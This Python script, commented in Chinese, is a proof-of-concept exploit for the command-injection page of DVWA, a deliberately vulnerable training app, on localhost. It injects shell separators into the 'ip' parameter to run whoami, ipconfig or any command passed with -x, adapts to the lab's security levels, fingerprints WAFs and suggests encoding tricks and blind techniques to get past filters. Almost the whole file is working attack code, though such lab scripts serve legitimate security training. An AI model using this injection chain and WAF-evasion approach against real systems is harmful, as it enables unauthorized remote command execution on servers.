#!/usr/bin/env python
"""DVWA 命令执行 PoC —— 执行 whoami / ipconfig。

只依赖 Python 标准库（不需要 requests、不需要 .venv），可单独拷走运行。
默认目标是本机 DVWA：http://127.0.0.1/vulnerabilities/exec/

用法:
    python poc_whoami.py
    python poc_whoami.py -l high
    python poc_whoami.py -c "PHPSESSID=xxxx" -x "whoami /all"
    python poc_whoami.py -x "ipconfig /all" -x "systeminfo"
    python poc_whoami.py --dry-run          # 只打印将要发送的 HTTP 请求

默认执行两条命令：whoami（当前账号）和 ipconfig（网络配置）。
每多一条 -x，就多执行一条命令，复用已探测到的分隔符。

原理（来自 vulnerabilities/exec/source/low.php）:
    服务端把 ip 原样拼进 shell_exec('ping  ' . $ip)，Windows 下由 cmd.exe 解释，
    所以 "127.0.0.1 & whoami" 会先 ping 再执行 whoami，回显落在 <pre> 里。

本脚本内置三层判别，失败时会告诉你卡在哪一层：
    1) 会话层   —— 302 跳 login.php / 页面是登录表单
    2) 网络层   —— 连接被拒绝、超时、连接重置
    3) 应用/WAF —— 状态码、Server 头、响应体指纹
"""

from __future__ import annotations

import argparse
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_TARGET = "http://127.0.0.1/vulnerabilities/exec/"
DEFAULT_COOKIE = "PHPSESSID=m2rf5dqfh939jj93nts9a96fi0"

# 按「最可能先成功」的顺序；high 级别只有不带空格的 | 能活下来
SEPARATORS = (" & ", " | ", "|", " && ", " ; ")

# 默认执行的命令：第一条用于探测分隔符，其余复用同一个分隔符
DEFAULT_COMMANDS = ("whoami", "ipconfig")

PRE_RE = re.compile(rb"<pre[^>]*>(.*?)</pre>", re.S | re.I)
BEGIN = "DSHPOCBEGIN"
END = "DSHPOCEND"

WAF_HINTS = (
    "cloudflare", "sucuri", "mod_security", "modsecurity", "akamai",
    "incapsula", "imperva", "aws waf", "安全狗", "云锁", "waf",
)


# --------------------------------------------------------------------------
# HTTP 底座
# --------------------------------------------------------------------------
def build_opener():
    """显式禁用代理：本机回环走代理会被误判成「连接失败」。"""
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


def post(target: str, cookie: str, level: str, ip_value: str, timeout: float = 20.0):
    """POST 一次，返回 dict(status, headers, body, url, elapsed, error)。"""
    body = urllib.parse.urlencode({"ip": ip_value, "Submit": "Submit"}).encode("utf-8")
    request = urllib.request.Request(target, data=body, method="POST")
    request.add_header("Cookie", f"{cookie}; security={level}")
    request.add_header("Content-Type", "application/x-www-form-urlencoded")
    request.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) DSH-PoC")
    request.add_header("Referer", target)

    started = time.perf_counter()
    result = {
        "status": 0, "headers": {}, "body": b"", "url": target,
        "elapsed": 0.0, "error": "",
    }
    try:
        with build_opener().open(request, timeout=timeout) as response:
            result.update(
                status=response.status,
                headers=dict(response.headers),
                body=response.read(),
                url=response.geturl(),
            )
    except urllib.error.HTTPError as exc:
        result.update(
            status=exc.code, headers=dict(exc.headers), body=exc.read(), url=exc.url
        )
    except Exception as exc:                                # noqa: BLE001
        result["error"] = f"{type(exc).__name__}: {exc}"
    result["elapsed"] = round(time.perf_counter() - started, 3)
    return result


def decode_block(block: bytes) -> str:
    """命令输出是 GBK（中文 Windows），页面本身是 UTF-8，逐级降级。"""
    for encoding in ("utf-8", "gbk", "latin-1"):
        try:
            return block.decode(encoding)
        except UnicodeDecodeError:
            continue
    return block.decode("utf-8", "replace")


def pre_text(body: bytes) -> str:
    blocks = PRE_RE.findall(body or b"")
    return "\n".join(decode_block(block) for block in blocks)


def build_payload(separator: str, command: str) -> str:
    """把命令塞进 ip 参数，用一对标记夹住输出，避免和 ping 自身的回显混在一起。"""
    return (
        f"127.0.0.1{separator}echo {BEGIN}"
        f"{separator}{command}"
        f"{separator}echo {END}"
    )


def extract_output(text: str) -> str | None:
    """取两个标记之间的内容；标记不完整返回 None（说明命令没执行）。"""
    start = text.find(BEGIN)
    stop = text.find(END)
    if start >= 0 and stop > start:
        return text[start + len(BEGIN):stop].strip("\r\n")
    return None


def page_title(body: bytes) -> str:
    match = re.search(rb"<title>(.*?)</title>", body or b"", re.S | re.I)
    return decode_block(match.group(1)).strip()[:60] if match else ""


# --------------------------------------------------------------------------
# 判别
# --------------------------------------------------------------------------
def looks_like_login(response: dict) -> bool:
    if "login.php" in (response.get("url") or ""):
        return True
    body = response.get("body") or b""
    return b"name=\"username\"" in body and b"name=\"password\"" in body


def looks_like_network_error(response: dict) -> bool:
    return response.get("status") == 0


def waf_signature(response: dict) -> str:
    """命中返回 WAF 特征字符串，否则返回空串。"""
    headers = {str(k).lower(): str(v) for k, v in (response.get("headers") or {}).items()}
    haystack = " ".join(headers.values()).lower() + " " + decode_block(
        (response.get("body") or b"")[:4096]
    ).lower()
    for marker in WAF_HINTS:
        if marker in haystack:
            return marker
    return ""


def describe_headers(response: dict) -> str:
    headers = {str(k).lower(): str(v) for k, v in (response.get("headers") or {}).items()}
    interesting = [
        f"{key}={headers[key]}"
        for key in ("server", "x-powered-by", "cf-ray", "x-sucuri-id", "x-waf",
                    "x-protected-by", "x-cdn")
        if key in headers
    ]
    return ", ".join(interesting) or "（无特征头）"


# --------------------------------------------------------------------------
# 主流程
# --------------------------------------------------------------------------
def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="DVWA 命令执行 PoC：执行 whoami / ipconfig（仅标准库）",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("-t", "--target", default=DEFAULT_TARGET)
    parser.add_argument("-c", "--cookie", default=DEFAULT_COOKIE)
    parser.add_argument("-l", "--level", default="low", choices=["low", "medium", "high"])
    parser.add_argument(
        "-x", "--cmd", action="append", default=None,
        help=f"要执行的命令，可重复多次；默认 {' + '.join(DEFAULT_COMMANDS)}",
    )
    parser.add_argument("--timeout", type=float, default=20.0)
    parser.add_argument("--dry-run", action="store_true", help="只打印将要发送的请求体")
    args = parser.parse_args(argv)

    print("=" * 68)
    print("  DVWA 命令执行 PoC  ->  whoami / ipconfig")
    print("=" * 68)
    print(f"  target : {args.target}")
    print(f"  level  : {args.level}")
    commands = args.cmd or list(DEFAULT_COMMANDS)
    print(f"  cmds   : {len(commands)} 条")
    for command in commands:
        print(f"           - {command}")
    print("-" * 68)

    # ---- 基线：先发一个完全无害的 IP，确认链路本身是通的 --------------
    baseline = post(args.target, args.cookie, args.level, "127.0.0.1", args.timeout)
    print(f"[基线] 127.0.0.1  ->  HTTP {baseline['status']}"
          f"  {len(baseline['body'])}B  {baseline['elapsed']}s")

    if looks_like_network_error(baseline):
        print(f"[-] 网络层失败：{baseline['error']}")
        print("    -> 服务没起 / 端口不对 / 被防火墙 DROP 或 REJECT")
        return 3

    if looks_like_login(baseline):
        print("[-] 会话层失败：目标跳到了登录页，PHPSESSID 无效或已过期")
        print("    -> 浏览器重新登录 DVWA，复制新的 PHPSESSID 用 -c 传入")
        print("    -> 这与防火墙无关")
        return 2

    baseline_pre = pre_text(baseline["body"])
    print(f"       <pre> 回显: {(baseline_pre.strip().splitlines() or ['（空）'])[0][:70]}")
    print(f"       特征头: {describe_headers(baseline)}")
    if baseline["status"] >= 400:
        print(f"[!] 基线就返回 {baseline['status']}，应用可能不可达或有前置拦截")
        sig = waf_signature(baseline)
        if sig:
            print(f"    命中 WAF 特征: {sig}")
        return 3

    # ---- 逐个分隔符尝试：先用第一条命令探测，成功后复用同一分隔符 ------
    print("-" * 68)
    probe_command = commands[0]

    for separator in SEPARATORS:
        if args.dry_run:
            print(f"[dry] 分隔符 {separator!r}")
            for command in commands:
                print(f"      ip={build_payload(separator, command)}")
            continue

        response = post(args.target, args.cookie, args.level,
                        build_payload(separator, probe_command), args.timeout)
        text = pre_text(response["body"])
        print(f"[试] {separator!r:<8} HTTP {response['status']}  "
              f"{len(response['body']):>6}B  {response['elapsed']:>6}s  "
              f"<pre> {len(text)}B")

        if looks_like_network_error(response):
            print(f"     [-] 网络层失败：{response['error']}")
            continue

        output = extract_output(text)
        if output is None:
            if "无效的 IP" in text or "invalid IP" in text:
                print("     [!] 页面提示「无效的 IP」-> 该级别是 impossible（白名单校验），不可注入")
                print("     -> 不是防火墙问题")
                return 1
            continue

        # 探测成功：剩下的命令复用同一个分隔符
        print("=" * 68)
        print(f"[+] PoC 成功，分隔符 {separator!r}，共执行 {len(commands)} 条命令")
        print("=" * 68)
        print(f"  payload : 127.0.0.1{separator}echo {BEGIN}"
              f"{separator}<命令>{separator}echo {END}")

        for index, command in enumerate(commands):
            if index == 0:
                item_output, elapsed = output, response["elapsed"]
            else:
                extra = post(args.target, args.cookie, args.level,
                             build_payload(separator, command), args.timeout)
                item_output = extract_output(pre_text(extra["body"]))
                elapsed = extra["elapsed"]
            print()
            print(f"  $ {command}    （{elapsed}s）")
            if item_output is None:
                print("      （取不到标记，这条命令可能被过滤或执行失败）")
            elif not item_output.strip():
                print("      （命令执行了，但没有输出）")
            else:
                for line in item_output.splitlines():
                    print(f"      {line}")
        print()
        print("=" * 68)
        return 0

    if args.dry_run:
        print("-" * 68)
        print("[dry] 以上是将会发送的 ip 参数，本次没有发出任何请求")
        return 0

    # ---- 全部失败：做防火墙 / 过滤判别 --------------------------------
    print("-" * 68)
    print("[!] 所有分隔符都没能执行命令，开始判别原因")
    print()
    last = post(args.target, args.cookie, args.level,
                f"127.0.0.1'\"%00<>&|`;(){{}}[]", args.timeout)
    print("[对照] 发送一个满是特殊字符的 IP")
    print(f"       状态码 : {last['status']}")
    print(f"       长度   : {len(last['body'])}B（基线 {len(baseline['body'])}B）")
    print(f"       耗时   : {last['elapsed']}s（基线 {baseline['elapsed']}s）")
    print(f"       标题   : {page_title(last['body']) or '（无）'}")
    print(f"       特征头 : {describe_headers(last)}")
    signature = waf_signature(last)
    if signature:
        print(f"       命中特征: {signature}")
    print()

    base_len = len(baseline["body"])
    diff = abs(len(last["body"]) - base_len) / max(base_len, 1)
    if last["status"] in (400, 403, 406, 418, 451, 501, 503):
        print(">>> 判定：WAF / 防火墙拦截（请求没进到 PHP）")
        print("    依据：注入请求状态码与基线不同，且是典型的拦截码")
        print("    处理：换分隔符、编码变形，或直接看 WAF 日志确认命中哪条规则")
    elif signature:
        print(">>> 判定：WAF 拦截（响应里出现 WAF 特征）")
    elif last["status"] == 200 and diff > 0.25:
        print(">>> 判定：响应体长度差异过大，可能有前置代理返回了不同页面")
        print("    处理：把两次响应体分别存下来 diff，多半是挑战页/拦截页")
    elif last["status"] == 200 and not pre_text(last["body"]).strip():
        print(">>> 判定：请求到了应用，但命令没执行、也没回显")
        print("    可能：级别黑名单把分隔符删干净了 / <pre> 内容被清空")
        print("    处理：降一级（low）复测，确认是过滤还是真的没注入点")
    elif last["status"] == 200:
        print(">>> 判定：页面正常返回，<pre> 里有内容但没有我们的标记")
        print("    可能：命令被执行但 echo 被拦，或 shell 被限制（disable_functions）")
        print("    处理：改用无回显技术（写文件 / 延时），确认执行通道是否可用")
    else:
        print(f">>> 判定：未分类，状态码 {last['status']}，请人工看响应体")

    return 1


if __name__ == "__main__":
    sys.exit(main())
